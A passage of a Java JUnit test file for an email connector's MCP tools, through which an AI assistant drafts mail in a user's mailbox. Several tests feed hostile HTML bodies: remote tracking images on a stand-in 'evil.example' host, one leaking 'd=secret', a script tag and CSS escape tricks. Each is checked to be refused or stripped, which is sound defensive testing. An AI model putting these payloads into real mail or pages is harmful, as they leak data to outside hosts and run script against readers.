/**
 * Copyright (C) 2026 eXo Platform SAS
 *
 *  This program is free software: you can redistribute it and/or modify
 * it under the terms of the GNU Affero General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * This program is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU Affero General Public License
 * along with this program.  If not, see <gnu.org/licenses>.
 */
package org.exoplatform.emailConnector.mcp;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;
import static org.mockito.ArgumentMatchers.any;
import static org.mockito.ArgumentMatchers.anyBoolean;
import static org.mockito.ArgumentMatchers.anyString;
import static org.mockito.ArgumentMatchers.eq;
import static org.mockito.Mockito.never;
import static org.mockito.Mockito.verify;
import static org.mockito.Mockito.when;

import java.util.Date;
import java.util.List;
import java.util.function.Consumer;

import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.mockito.ArgumentCaptor;
import org.mockito.Mockito;
import org.mockito.MockedStatic;

import com.fasterxml.jackson.databind.ObjectMapper;

import org.exoplatform.commons.exception.ObjectNotFoundException;
import org.exoplatform.commons.utils.CommonsUtils;
import org.exoplatform.emailConnector.exception.ScheduledSendConflictException;
import org.exoplatform.emailConnector.mcp.model.EmailDraftModel;
import org.exoplatform.emailConnector.mcp.model.RefusedDocumentModel;
import org.exoplatform.emailConnector.constant.DocumentRefusalReason;
import org.exoplatform.emailConnector.model.DocumentAttachments;
import org.exoplatform.emailConnector.model.EmailAttachment;
import org.exoplatform.emailConnector.model.RefusedDocument;
import org.exoplatform.emailConnector.model.Email;
import org.exoplatform.emailConnector.model.EmailBox;
import org.exoplatform.emailConnector.model.EmailContent;
import org.exoplatform.emailConnector.model.EmailRecipient;
import org.exoplatform.emailConnector.model.EmailSender;
import org.exoplatform.emailConnector.model.EmailSignature;
import org.exoplatform.emailConnector.model.MailFolder;
import org.exoplatform.emailConnector.service.EmailBoxService;
import org.exoplatform.emailConnector.service.EmailDelegationService;
import org.exoplatform.emailConnector.service.EmailScheduledSendService;
import org.exoplatform.emailConnector.service.EmailSignatureService;
import org.exoplatform.emailConnector.service.ReadReceiptService;
import org.exoplatform.emailConnector.service.UserEmailSettingService;

import io.meeds.portal.permlink.model.PermanentLinkObject;
import io.meeds.portal.permlink.service.PermanentLinkService;
import io.meeds.social.timezone.service.UserTimeZoneService;

/**
 * The draft tools (EXO-91674): an assistant prepares mail as drafts of the user's own
 * mailbox, which the user reviews, edits and sends -- or has sent as they now stand.
 */
class EmailMcpToolDraftsTest {

  private static final String   USERNAME   = "testuser1";

  private static final String   DRAFT_ID   = "draft-1";

  /** A signature whose logo is a portal address, which the body cleaning would drop. */
  private static final String   SIGNATURE  = "<p>Jane Doe, eXo</p><img src=\"/email-connector/rest/user-email-setting/signature/image?v=1\">";

  private static final String   SIGNATURE_BLOCK = "<div class=\"ec-signature\">" + SIGNATURE + "</div>";

  private static final String   LINK       = "https://exo.example.com/portal/dw?openEmailBox=true&folder=DRAFTS";

  /** Where a document opens, its id appended, as the tool's document link builds it. */
  private static final String   DOCUMENT_LINK = "https://exo.example.com/portal/dw/documents?documentPreviewId=";

  /** A document no link can be built for. */
  private static final String   NO_LINK_DOCUMENT = "no-link";

  private EmailBoxService       emailBoxService;

  private EmailSignatureService emailSignatureService;

  private EmailMcpTool          emailMcpTool;

  /**
   * A tool over mocked services, acting as {@link #USERNAME}, with a fixed drafts link
   * and the user's signature switched on.
   */
  @BeforeEach
  void setUp() {
    emailBoxService = Mockito.mock(EmailBoxService.class);
    emailSignatureService = Mockito.mock(EmailSignatureService.class);
    emailMcpTool = new EmailMcpTool(emailBoxService,
                                    Mockito.mock(UserEmailSettingService.class),
                                    Mockito.mock(EmailDelegationService.class),
                                    Mockito.mock(ReadReceiptService.class),
                                    emailSignatureService,
                                    Mockito.mock(EmailScheduledSendService.class),
                                    Mockito.mock(UserTimeZoneService.class)) {
      @Override
      public String getCurrentUserName() {
        return USERNAME;
      }

      @Override
      String draftsLink() {
        return LINK;
      }

      @Override
      String documentLink(String documentId) {
        return NO_LINK_DOCUMENT.equals(documentId) ? null : DOCUMENT_LINK + documentId;
      }
    };
    when(emailSignatureService.getEmailSignature(USERNAME)).thenReturn(new EmailSignature(null, SIGNATURE, null, false, null));
  }

  /**
   * A stored draft of the user's own mailbox.
   *
   * @param subject its subject
   * @param body its HTML body
   * @param to its recipients
   * @return the draft
   */
  private static Email storedDraft(String subject, String body, String... to) {
    Email draft = new Email();
    draft.setDraftLocalId(DRAFT_ID);
    draft.setFolder(MailFolder.DRAFTS);
    draft.setSubject(subject);
    draft.setContent(new EmailContent(body, null, null));
    draft.getContent().setHtml(true);
    draft.setTo(recipients(to));
    draft.setCc(List.of());
    draft.setBcc(List.of());
    draft.setMailHeaderId("<draft-mid@example.com>");
    draft.setThreadId("thread-9");
    draft.setDraftUpdatedDate(new Date());
    draft.setDraftRevision(1L);
    return draft;
  }

  /**
   * Recipients of the given addresses.
   *
   * @param addresses the addresses
   * @return the recipients
   */
  private static List<EmailRecipient> recipients(String... addresses) {
    return java.util.Arrays.stream(addresses).map(address -> new EmailRecipient(null, address, null, false)).toList();
  }

  /**
   * The draft saveDraft was handed, after checking it was pushed to the mail server.
   *
   * @return the saved draft
   * @throws Exception never, the service is mocked
   */
  private Email savedDraft() throws Exception {
    ArgumentCaptor<Email> captor = ArgumentCaptor.forClass(Email.class);
    verify(emailBoxService).saveDraft(captor.capture(), eq(USERNAME), eq(true));
    return captor.getValue();
  }

  /**
   * Makes saveDraft answer with a stored row saying what it was given, carrying a
   * minted Message-ID on a first save, as the service does.
   *
   * @throws Exception never, the service is mocked
   */
  private void saveDraftEchoes() throws Exception {
    when(emailBoxService.saveDraft(any(Email.class), eq(USERNAME), eq(true))).thenAnswer(invocation -> {
      Email draft = invocation.getArgument(0);
      Email stored = storedDraft(draft.getSubject(), draft.getContent().getBody());
      stored.setTo(draft.getTo());
      stored.setCc(draft.getCc());
      stored.setBcc(draft.getBcc());
      if (draft.getDraftLocalId() == null) {
        stored.setMailHeaderId("<minted@example.com>");
      }
      return stored;
    });
  }

  // --- create_email_draft ----------------------------------------------------

  /** A new draft is saved and pushed with the user's signature under the body. */
  @Test
  void createEmailDraftSavesASignedDraftAndReturnsItsHandles() throws Exception {
    saveDraftEchoes();

    EmailDraftModel model = emailMcpTool.createEmailDraft(List.of("bob@acme.com"),
                                                          "Hello",
                                                          "<p>Hi Bob</p>",
                                                          List.of("carol@acme.com"),
                                                          null,
                                                          null,
                                                          null, null);

    Email saved = savedDraft();
    assertEquals("Hello", saved.getSubject());
    assertEquals("bob@acme.com", saved.getTo().get(0).getAddress());
    assertEquals("carol@acme.com", saved.getCc().get(0).getAddress());
    assertEquals("<p>Hi Bob</p><br><br>" + SIGNATURE_BLOCK, saved.getContent().getBody());
    assertTrue(saved.getContent().isHtml());
    assertEquals(null, saved.getMailHeaderId(), "a new mail threads under nothing");
    assertEquals(DRAFT_ID, model.getDraftId());
    assertEquals("<minted@example.com>", model.getMessageId());
    assertEquals(LINK, model.getLink());
    String json = new ObjectMapper().writeValueAsString(model);
    assertTrue(json.contains("\"draft_id\":\"draft-1\"") && json.contains("\"message_id\""), json);
  }

  /** No signature when the caller asks for none, nor when the user turned theirs off. */
  @Test
  void createEmailDraftLeavesTheSignatureOutWhenAskedOrSwitchedOff() throws Exception {
    saveDraftEchoes();
    emailMcpTool.createEmailDraft(List.of("bob@acme.com"), "Hello", "<p>Hi</p>", null, null, null, false, null);
    assertEquals("<p>Hi</p>", savedDraft().getContent().getBody());

    Mockito.clearInvocations(emailBoxService);
    when(emailSignatureService.getEmailSignature(USERNAME)).thenReturn(new EmailSignature(false, SIGNATURE, null, false, null));
    emailMcpTool.createEmailDraft(List.of("bob@acme.com"), "Hello", "<p>Hi</p>", null, null, null, null, null);
    assertEquals("<p>Hi</p>", savedDraft().getContent().getBody());
  }

  /**
   * A reply draft hands the service the parent's Message-ID, which it turns into
   * In-Reply-To and References at the first save, and answers the parent's sender.
   */
  @Test
  void createEmailDraftAsAReplyThreadsUnderTheMailAndAnswersItsSender() throws Exception {
    saveDraftEchoes();
    Email row = new Email();
    row.setId(42L);
    row.setMailRemoteId(777L);
    row.setFolder(MailFolder.INBOX);
    when(emailBoxService.getOwnMailboxEmailById(42L, USERNAME)).thenReturn(row);
    Email original = new Email();
    original.setId(42L);
    original.setMailHeaderId("<parent@acme.com>");
    original.setSubject("Your offer");
    original.setSender(new EmailSender("Alice", "alice@acme.com", null, null));
    when(emailBoxService.getEmailByMailRemoteIdAndUserId(eq(777L),
                                                         eq(USERNAME),
                                                         eq(MailFolder.INBOX),
                                                         anyBoolean(),
                                                         anyBoolean(),
                                                         anyBoolean(),
                                                         anyBoolean())).thenReturn(original);

    emailMcpTool.createEmailDraft(null, null, "<p>Thanks</p>", null, null, 42L, false, null);

    Email saved = savedDraft();
    assertEquals("<parent@acme.com>", saved.getMailHeaderId());
    assertEquals("Re: Your offer", saved.getSubject());
    assertEquals(List.of("alice@acme.com"), saved.getTo().stream().map(EmailRecipient::getAddress).toList());
  }

  /** A new mail with no recipient, or a recipient that is not a bare address, is refused. */
  @Test
  void createEmailDraftRefusesAMailWithNoRecipientOrANamedAddress() throws Exception {
    assertThrows(IllegalArgumentException.class,
                 () -> emailMcpTool.createEmailDraft(List.of(" "), "Hello", "<p>Hi</p>", null, null, null, null, null));
    assertThrows(IllegalArgumentException.class,
                 () -> emailMcpTool.createEmailDraft(List.of("Bob <bob@acme.com>"), "Hello", "<p>Hi</p>", null, null, null, null, null));
    verify(emailBoxService, never()).saveDraft(any(), anyString(), anyBoolean());
  }

  /**
   * A body that would load anything from the internet when the user opens the draft --
   * an image, a background, a CSS address -- is refused and nothing is saved: a draft is
   * shown to its owner without the cleaning received mail gets.
   */
  @Test
  void createEmailDraftRefusesABodyThatLoadsRemoteContent() throws Exception {
    for (String body : List.of("<p>Hi</p><img src=\"https://evil.example/t.gif?d=secret\">",
                               "<p style=\"background:url(https://evil.example/t.gif)\">Hi</p>",
                               "<table background=\"https://evil.example/t.gif\"><tr><td>Hi</td></tr></table>")) {
      IllegalArgumentException refusal = assertThrows(IllegalArgumentException.class,
                                                      () -> emailMcpTool.createEmailDraft(List.of("bob@acme.com"), "Hello", body, null, null, null, null, null),
                                                      body);
      assertTrue(refusal.getMessage().contains("Nothing was saved"), refusal.getMessage());
    }
    verify(emailBoxService, never()).saveDraft(any(), anyString(), anyBoolean());
  }

  /** A body showing an image is refused at creation as at update: what is written here can be changed here. */
  @Test
  void createEmailDraftRefusesABodyShowingAnImage() throws Exception {
    for (String body : List.of("<p>Logo</p><img src=\"data:image/png;base64,AAAA\">",
                               "<body style=\"background:url(data:image/png;base64,AAAA)\"><p>Hi</p></body>",
                               "<body background=\"data:image/png;base64,AAAA\"><p>Hi</p></body>",
                               // kept by either parse: the head's style sheet
                               "<html><head><style>p { background: url(data:image/png;base64,AAAA) }</style></head><body><p>Hi</p></body></html>")) {
      assertThrows(IllegalArgumentException.class,
                   () -> emailMcpTool.createEmailDraft(List.of("bob@acme.com"), "Hello", body, null, null, null, null, null),
                   body);
    }
    verify(emailBoxService, never()).saveDraft(any(), anyString(), anyBoolean());
  }

  /** What the body may carry is kept; what would run is taken out. */
  @Test
  void createEmailDraftKeepsFormattingAndLinksAndDropsScripts() throws Exception {
    saveDraftEchoes();
    emailMcpTool.createEmailDraft(List.of("bob@acme.com"),
                                  "Hello",
                                  "<p><b>Hi</b> <a href=\"https://www.exoplatform.com\">eXo</a></p><script>alert(1)</script>",
                                  null,
                                  null,
                                  null,
                                  false, null);
    String body = savedDraft().getContent().getBody();
    assertTrue(body.contains("<b>Hi</b>") && body.contains("href=\"https://www.exoplatform.com\""), body);
    assertFalse(body.contains("script"), body);
  }

  // --- documents attached to a draft (EXO-91676) ------------------------------

  /**
   * The draft as the service answers once documents are attached: carrying a file.
   *
   * @param fileName the name of the file it carries
   * @return the draft
   */
  private static Email draftCarrying(String fileName) {
    Email draft = storedDraft("Campaign", "<p>Hi</p>", "bob@acme.com");
    draft.getContent()
         .setAttachments(List.of(new EmailAttachment(7L, null, null, fileName, "application/pdf", null, MailFolder.DRAFTS, 55L,
                                                     12L, null)));
    return draft;
  }

  /**
   * Documents named on create are attached to the draft once it is saved, and the
   * answer names the files the draft carries and, in words, each document refused.
   *
   * @throws Exception never, the services are mocked
   */
  @Test
  void createEmailDraftAttachesTheNamedDocumentsAndNamesTheRefusedOnes() throws Exception {
    saveDraftEchoes();
    when(emailBoxService.addDocumentAttachments(DRAFT_ID, USERNAME, List.of("doc-1", "secret")))
                                                                                             .thenReturn(new DocumentAttachments(draftCarrying("brochure.pdf"),
                                                                                                                                 List.of(new RefusedDocument("secret",
                                                                                                                                                             null,
                                                                                                                                                             DocumentRefusalReason.NO_ACCESS))));

    EmailDraftModel model = emailMcpTool.createEmailDraft(List.of("bob@acme.com"), "Campaign", "<p>Hi</p>", null, null, null,
                                                          false, List.of("doc-1", "secret"));

    assertEquals(List.of("brochure.pdf"), model.getAttachments());
    assertEquals(List.of(new RefusedDocumentModel("secret", null, "The user cannot open this document.")),
                 model.getRefusedDocuments());
    verify(emailBoxService).addDocumentAttachments(DRAFT_ID, USERNAME, List.of("doc-1", "secret"));
  }

  /**
   * A document whose space keeps its documents inside is named refused with the link to
   * put in the mail instead of the file, absolute since the mail is read elsewhere; a
   * shortcut's link names the document it points to, under the id the caller gave. When
   * no link can be built, it is named refused without one, and without the advice. A
   * document refused for another reason never gets a link.
   *
   * @throws Exception never, the services are mocked
   */
  @Test
  void createEmailDraftNamesADocumentKeptInsideItsSpaceWithTheLinkToSendInstead() throws Exception {
    saveDraftEchoes();
    List<String> ids = List.of("plan", "shortcut", NO_LINK_DOCUMENT, "secret");
    when(emailBoxService.addDocumentAttachments(DRAFT_ID, USERNAME, ids))
                                                                       .thenReturn(new DocumentAttachments(storedDraft("Campaign",
                                                                                                                       "<p>Hi</p>",
                                                                                                                       "bob@acme.com"),
                                                                                                           List.of(new RefusedDocument("plan",
                                                                                                                                       "plan.pdf",
                                                                                                                                       DocumentRefusalReason.KEPT_INSIDE),
                                                                                                                   new RefusedDocument("shortcut",
                                                                                                                                       "deck.pdf",
                                                                                                                                       DocumentRefusalReason.KEPT_INSIDE,
                                                                                                                                       "target"),
                                                                                                                   new RefusedDocument(NO_LINK_DOCUMENT,
                                                                                                                                       "memo.pdf",
                                                                                                                                       DocumentRefusalReason.KEPT_INSIDE),
                                                                                                                   new RefusedDocument("secret",
                                                                                                                                       null,
                                                                                                                                       DocumentRefusalReason.NO_ACCESS))));

    EmailDraftModel model = emailMcpTool.createEmailDraft(List.of("bob@acme.com"), "Campaign", "<p>Hi</p>", null, null, null,
                                                          false, ids);

    String keptInside = "Sending this document as a file is disabled by its space's settings.";
    assertEquals(List.of(new RefusedDocumentModel("plan",
                                                  "plan.pdf",
                                                  keptInside + " Put the link given with it in the mail instead.",
                                                  DOCUMENT_LINK + "plan"),
                         new RefusedDocumentModel("shortcut",
                                                  "deck.pdf",
                                                  keptInside + " Put the link given with it in the mail instead.",
                                                  DOCUMENT_LINK + "target"),
                         new RefusedDocumentModel(NO_LINK_DOCUMENT, "memo.pdf", keptInside),
                         new RefusedDocumentModel("secret", null, "The user cannot open this document.")),
                 model.getRefusedDocuments());
  }

  /**
   * A document's link is the address Documents' permanent link resolves to, on this
   * deployment's domain; none when the permanent link cannot be resolved, as when the
   * Documents add-on is not deployed.
   *
   * @throws Exception never, the services are mocked
   */
  @Test
  void aDocumentsLinkIsItsPermanentLinkOnTheCurrentDomain() throws Exception {
    EmailMcpTool tool = new EmailMcpTool(emailBoxService,
                                         Mockito.mock(UserEmailSettingService.class),
                                         Mockito.mock(EmailDelegationService.class),
                                         Mockito.mock(ReadReceiptService.class),
                                         emailSignatureService,
                                         Mockito.mock(EmailScheduledSendService.class),
                                         Mockito.mock(UserTimeZoneService.class));
    PermanentLinkService permanentLinkService = Mockito.mock(PermanentLinkService.class);
    when(permanentLinkService.getLink(new PermanentLinkObject("document", "plan"))).thenReturn("/portal/dw/documents?documentPreviewId=plan");
    when(permanentLinkService.getLink(new PermanentLinkObject("document", "gone"))).thenThrow(new ObjectNotFoundException("gone"));
    try (MockedStatic<CommonsUtils> commonsUtils = Mockito.mockStatic(CommonsUtils.class)) {
      commonsUtils.when(() -> CommonsUtils.getService(PermanentLinkService.class)).thenReturn(permanentLinkService);
      commonsUtils.when(CommonsUtils::getCurrentDomain).thenReturn("https://exo.example.com/");

      assertEquals("https://exo.example.com/portal/dw/documents?documentPreviewId=plan", tool.documentLink("plan"));
      assertEquals(null, tool.documentLink("gone"));

      commonsUtils.when(() -> CommonsUtils.getService(PermanentLinkService.class)).thenReturn(null);
      assertEquals(null, tool.documentLink("plan"));
    }
  }

  /**
   * A draft named with no document attaches nothing and says nothing was refused.
   *
   * @throws Exception never, the services are mocked
   */
  @Test
  void createEmailDraftWithoutDocumentsAttachesNothing() throws Exception {
    saveDraftEchoes();

    EmailDraftModel model = emailMcpTool.createEmailDraft(List.of("bob@acme.com"), "Hello", "<p>Hi</p>", null, null, null, false,
                                                          List.of(" "));

    verify(emailBoxService, never()).addDocumentAttachments(anyString(), anyString(), any());
    assertEquals(null, model.getRefusedDocuments());
  }

  /**
   * More documents than one call attaches are refused before the draft is saved, so a
   * refused call leaves nothing behind.
   *
   * @throws Exception never, the services are mocked
   */
  @Test
  void createEmailDraftRefusesTooManyDocumentsBeforeSavingAnything() throws Exception {
    List<String> ids = java.util.stream.IntStream.rangeClosed(1, 21).mapToObj(i -> "doc-" + i).toList();

    IllegalArgumentException refusal = assertThrows(IllegalArgumentException.class,
                                                    () -> emailMcpTool.createEmailDraft(List.of("bob@acme.com"), "Hello",
                                                                                        "<p>Hi</p>", null, null, null, false,
                                                                                        ids));

    assertTrue(refusal.getMessage().contains("Nothing was saved"));
    verify(emailBoxService, never()).saveDraft(any(Email.class), anyString(), anyBoolean());
  }

  /**
   * The limit counts documents as the service does, an id repeated with spaces once:
   * twenty documents and a repeat of one of them are not refused.
   *
   * @throws Exception never, the services are mocked
   */
  @Test
  void createEmailDraftCountsARepeatedDocumentOnce() throws Exception {
    saveDraftEchoes();
    List<String> ids = new java.util.ArrayList<>(java.util.stream.IntStream.rangeClosed(1, 20).mapToObj(i -> "doc-" + i).toList());
    ids.add(" doc-1 ");

    emailMcpTool.createEmailDraft(List.of("bob@acme.com"), "Hello", "<p>Hi</p>", null, null, null, false, ids);

    verify(emailBoxService).addDocumentAttachments(DRAFT_ID, USERNAME, ids);
  }

  /**
   * A failure followed by a draft that cannot be read again is answered without a claim
   * about its attachments: the caller is sent to the Email app, not to a list that does
   * not say what the draft carries.
   *
   * @throws Exception never, the services are mocked
   */
  @Test
  void createEmailDraftSendsTheUserToTheAppWhenTheDraftCannotBeReadAfterAFailure() throws Exception {
    saveDraftEchoes();
    when(emailBoxService.addDocumentAttachments(DRAFT_ID, USERNAME, List.of("doc-1"))).thenThrow(new IllegalStateException("down"));
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenThrow(new IllegalStateException("down"));

    EmailDraftModel model = emailMcpTool.createEmailDraft(List.of("bob@acme.com"), "Hello", "<p>Hi</p>", null, null, null, false,
                                                          List.of("doc-1"));

    assertEquals(DRAFT_ID, model.getDraftId());
    assertTrue(model.getRefusedDocuments().get(0).getReason().contains("check the draft in the Email app"));
  }

  /**
   * A failure followed by a draft found gone on the second read is answered as gone,
   * not as a draft to check in the Email app.
   *
   * @throws Exception never, the services are mocked
   */
  @Test
  void createEmailDraftSaysTheDraftWasGoneWhenItIsGoneAfterAFailure() throws Exception {
    saveDraftEchoes();
    when(emailBoxService.addDocumentAttachments(DRAFT_ID, USERNAME, List.of("doc-1"))).thenThrow(new IllegalStateException("down"));

    EmailDraftModel model = emailMcpTool.createEmailDraft(List.of("bob@acme.com"), "Hello", "<p>Hi</p>", null, null, null, false,
                                                          List.of("doc-1"));

    assertTrue(model.getRefusedDocuments().get(0).getReason().contains("no longer found"));
  }

  /**
   * A draft gone when its documents are added is answered as such, not as a failure to
   * check the draft's attachments for.
   *
   * @throws Exception never, the services are mocked
   */
  @Test
  void createEmailDraftSaysTheDraftWasGoneWhenItsDocumentsFindNoDraft() throws Exception {
    saveDraftEchoes();

    EmailDraftModel model = emailMcpTool.createEmailDraft(List.of("bob@acme.com"), "Hello", "<p>Hi</p>", null, null, null, false,
                                                          List.of("doc-1"));

    assertTrue(model.getRefusedDocuments().get(0).getReason().contains("no longer found"));
    verify(emailBoxService, never()).getDraft(anyString(), anyString());
  }

  /**
   * Documents named on update are added after the change is saved, to the draft the
   * change was saved on.
   *
   * @throws Exception never, the services are mocked
   */
  @Test
  void updateEmailDraftAddsTheNamedDocumentsAfterTheChange() throws Exception {
    saveDraftEchoes();
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(storedDraft("Hello", "<p>Hi</p>", "bob@acme.com"));
    when(emailBoxService.addDocumentAttachments(DRAFT_ID, USERNAME, List.of("doc-1")))
                                                                                    .thenReturn(new DocumentAttachments(draftCarrying("case.pdf"),
                                                                                                                        List.of()));

    EmailDraftModel model = emailMcpTool.updateEmailDraft(DRAFT_ID, null, null, null, null, null, 1L, List.of("doc-1"));

    org.mockito.InOrder order = org.mockito.Mockito.inOrder(emailBoxService);
    order.verify(emailBoxService).saveDraft(any(Email.class), eq(USERNAME), eq(true));
    order.verify(emailBoxService).addDocumentAttachments(DRAFT_ID, USERNAME, List.of("doc-1"));
    assertEquals(List.of("case.pdf"), model.getAttachments());
  }

  /**
   * Once the change is saved, a draft found scheduled when its documents are added is
   * answered as saved, every document refused in words: an error would say the change
   * was not made.
   *
   * @throws Exception never, the services are mocked
   */
  @Test
  void updateEmailDraftAnswersTheSavedChangeWhenTheDraftIsScheduledMeanwhile() throws Exception {
    saveDraftEchoes();
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(storedDraft("Hello", "<p>Hi</p>", "bob@acme.com"));
    when(emailBoxService.addDocumentAttachments(DRAFT_ID, USERNAME, List.of("doc-1")))
                                                                                    .thenThrow(new ScheduledSendConflictException(ScheduledSendConflictException.LOCKED));

    EmailDraftModel model = emailMcpTool.updateEmailDraft(DRAFT_ID, null, "New subject", null, null, null, 1L, List.of("doc-1"));

    assertEquals(DRAFT_ID, model.getDraftId());
    assertEquals("New subject", model.getSubject());
    assertEquals(1, model.getRefusedDocuments().size());
    assertEquals("doc-1", model.getRefusedDocuments().get(0).getDocumentId());
    assertTrue(model.getRefusedDocuments().get(0).getReason().contains("scheduled"));
  }

  /**
   * A draft created and then failing part way through its documents is still answered
   * as created, with its draft_id -- an error would have the caller create it a second
   * time -- and with the files it carries as read again after the failure, so a file
   * that got there before it is not named again.
   *
   * @throws Exception never, the services are mocked
   */
  @Test
  void createEmailDraftAnswersTheCreatedDraftAsStoredWhenItsDocumentsFailPartWay() throws Exception {
    saveDraftEchoes();
    when(emailBoxService.addDocumentAttachments(DRAFT_ID, USERNAME, List.of("doc-1", "doc-1 ")))
                                                                                             .thenThrow(new IllegalStateException("store down"));
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(draftCarrying("brochure.pdf"));

    EmailDraftModel model = emailMcpTool.createEmailDraft(List.of("bob@acme.com"), "Hello", "<p>Hi</p>", null, null, null, false,
                                                          List.of("doc-1", "doc-1 "));

    assertEquals(DRAFT_ID, model.getDraftId());
    assertEquals(List.of("brochure.pdf"), model.getAttachments());
    assertEquals(1, model.getRefusedDocuments().size());
    assertEquals("doc-1", model.getRefusedDocuments().get(0).getDocumentId());
    assertTrue(model.getRefusedDocuments().get(0).getReason().contains("may be on the draft anyway"));
  }

  // --- update_email_draft ----------------------------------------------------

  /** Only the fields given change: the user's own edits to the others are kept. */
  @Test
  void updateEmailDraftKeepsWhatTheUserEditedInTheFieldsNotGiven() throws Exception {
    saveDraftEchoes();
    Email stored = storedDraft("Hello", "<p>Edited by hand</p>", "bob@acme.com");
    stored.setCc(recipients("carol@acme.com"));
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(stored);

    emailMcpTool.updateEmailDraft(DRAFT_ID, null, "New subject", null, null, null, 1L, null);

    Email saved = savedDraft();
    assertEquals(DRAFT_ID, saved.getDraftLocalId());
    assertEquals("New subject", saved.getSubject());
    assertEquals("<p>Edited by hand</p>", saved.getContent().getBody());
    assertEquals("bob@acme.com", saved.getTo().get(0).getAddress());
    assertEquals("carol@acme.com", saved.getCc().get(0).getAddress());
  }

  /**
   * The save carries the revision after the one read, and a save the storage dropped --
   * the app saved the draft meanwhile -- is reported, never answered as done.
   */
  @Test
  void updateEmailDraftNeverPutsBackWhatTheUserChangedMeanwhile() throws Exception {
    Email stored = storedDraft("Hello", "<p>Hi</p>", "bob@acme.com");
    stored.setDraftRevision(4L);
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(stored);
    Email editedInTheApp = storedDraft("Hello", "<p>The user's newer words</p>", "bob@acme.com");
    when(emailBoxService.saveDraft(any(Email.class), eq(USERNAME), eq(true))).thenReturn(editedInTheApp);

    IllegalArgumentException refusal = assertThrows(IllegalArgumentException.class,
                                                    () -> emailMcpTool.updateEmailDraft(DRAFT_ID, null, "New subject", null, null, null, 4L, null));
    assertTrue(refusal.getMessage().contains("nothing of your change was saved"), refusal.getMessage());
    assertEquals(5L, savedDraft().getDraftRevision());
  }

  /** A draft saved since the revision the agent read is refused, and nothing is saved. */
  @Test
  void updateEmailDraftRefusesADraftSavedSinceItWasRead() throws Exception {
    Email stored = storedDraft("Hello", "<p>The user's newer words</p>", "bob@acme.com");
    stored.setDraftRevision(7L);
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(stored);

    assertThrows(IllegalArgumentException.class,
                 () -> emailMcpTool.updateEmailDraft(DRAFT_ID, null, null, "<p>Built from an older read</p>", null, null, 6L, null));
    verify(emailBoxService, never()).saveDraft(any(), anyString(), anyBoolean());

    saveDraftEchoes();
    emailMcpTool.updateEmailDraft(DRAFT_ID, null, null, "<p>Built from this read</p>", null, null, 7L, null);
    assertEquals("<p>Built from this read</p>", savedDraft().getContent().getBody());
  }

  /**
   * A whole body given back keeps the user's signature block as it is, logo included,
   * while the text the model wrote around it is cleaned like a new body.
   */
  @Test
  void updateEmailDraftKeepsTheSignatureAndCleansTheRest() throws Exception {
    saveDraftEchoes();
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(storedDraft("Hello", "<p>Hi</p>", "bob@acme.com"));

    emailMcpTool.updateEmailDraft(DRAFT_ID, null, null, "<p>New words</p><br><br>" + SIGNATURE_BLOCK, null, null, 1L, null);
    assertEquals("<p>New words</p><br><br>" + SIGNATURE_BLOCK, savedDraft().getContent().getBody(), "the current block, kept as it is");

    Mockito.clearInvocations(emailBoxService);
    String formatted = "<p><b>Bold</b> <i>words</i> and <a href=\"https://www.exoplatform.com\">a link</a></p>";
    emailMcpTool.updateEmailDraft(DRAFT_ID, null, null, formatted, null, null, 1L, null);
    String kept = savedDraft().getContent().getBody();
    assertTrue(kept.startsWith("<p><b>Bold</b> <i>words</i> and <a href=\"https://www.exoplatform.com\"") && kept.endsWith(">a link</a></p>"),
               "text, formatting and links lose nothing: " + kept);

    Mockito.clearInvocations(emailBoxService);
    assertThrows(IllegalArgumentException.class,
                 () -> emailMcpTool.updateEmailDraft(DRAFT_ID, null, null, "<img src=\"https://evil.example/t.gif\">" + SIGNATURE_BLOCK, null, null, 1L, null));
    verify(emailBoxService, never()).saveDraft(any(), anyString(), anyBoolean());
  }

  /**
   * A body the user wrote in the Email app is never stored poorer than they left it: an
   * image they pasted, a quoted mail's remote image, make it refused, nothing saved.
   */
  @Test
  void updateEmailDraftRefusesABodyItWouldStripOfTheUsersContent() throws Exception {
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(storedDraft("Hello", "<p>Hi</p>", "bob@acme.com"));
    for (String body : List.of("<p>See below</p><img src=\"/email-connector/rest/email-box/drafts/draft-1/attachments/3\">",
                               "<table><tr><td background=\"/portal/rest/banner.png\">Hi</td></tr></table>",
                               "<table><tr><td background=\"cid:logo@acme.com\">Hi</td></tr></table>",
                               "<p>Hi</p><img src=\"data:application/octet-stream;base64,AAAA\">",
                               "<p>Hi</p><img src=\" cid:logo@acme.com\">",
                               "<p style=\"background-image:u\\72l('/portal/rest/banner.png')\">Hi</p>",
                               "<p style=\"background:image-set('/portal/rest/banner.png' 1x)\">Hi</p>",
                               "<p style=\"background:src(data:image/png;base64,AAAA)\">Hi</p>",
                               "<p style=\"background:image('/portal/rest/banner.png')\">Hi</p>",
                               "<p style=\"background:cross-fade(none, none, 50%)\">Hi</p>",
                               "<p style=\"background:element(#logo)\">Hi</p>",
                               "<p>Logo</p><img src=\"data:image/png;base64,AAAA\">",
                               "<p style=\"background-image:url('/portal/rest/banner.png')\">Hi</p>",
                               "<style>p { background: url(/portal/rest/banner.png) }</style><p>Hi</p>",
                               "<p>Thanks</p><blockquote><img src=\"https://news.acme.com/banner.png\"></blockquote>")) {
      IllegalArgumentException refusal = assertThrows(IllegalArgumentException.class,
                                                      () -> emailMcpTool.updateEmailDraft(DRAFT_ID, null, null, body, null, null, 1L, null),
                                                      body);
      assertTrue(refusal.getMessage().contains("Email app"), refusal.getMessage());
    }
